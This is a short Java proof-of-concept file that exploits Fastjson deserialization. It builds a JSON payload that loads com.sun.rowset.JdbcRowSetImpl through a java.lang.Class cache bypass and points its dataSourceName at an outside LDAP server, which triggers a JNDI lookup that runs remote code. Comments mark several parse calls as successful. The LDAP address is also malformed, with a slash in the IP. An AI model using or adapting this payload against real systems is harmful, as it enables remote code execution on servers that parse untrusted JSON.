package com.nk7.test;

import com.alibaba.fastjson.JSON;

public class TestPoc {
    public static void main(String[] args) {
        String payload = "{\n" +
                "    \"rand1\": {\n" +
                "        \"@type\": \"java.lang.Class\", \n" +
                "        \"val\": \"com.sun.rowset.JdbcRowSetImpl\"\n" +
                "    }, \n" +
                "    \"rand2\": {\n" +
                "        \"@type\": \"com.sun.rowset.JdbcRowSetImpl\", \n" +
                "        \"dataSourceName\": \"ldap://192.168/142.132:9473/WinCalc\", \n" +
        "        \"autoCommit\": true\n" +
                "    }\n" +
                "}";
        //JSON.parse(payload); 成功
        //JSON.parseObject(payload); 成功
        //JSON.parseObject(payload,Object.class); 成功
        JSON.parseObject(payload, User.class);
    }
}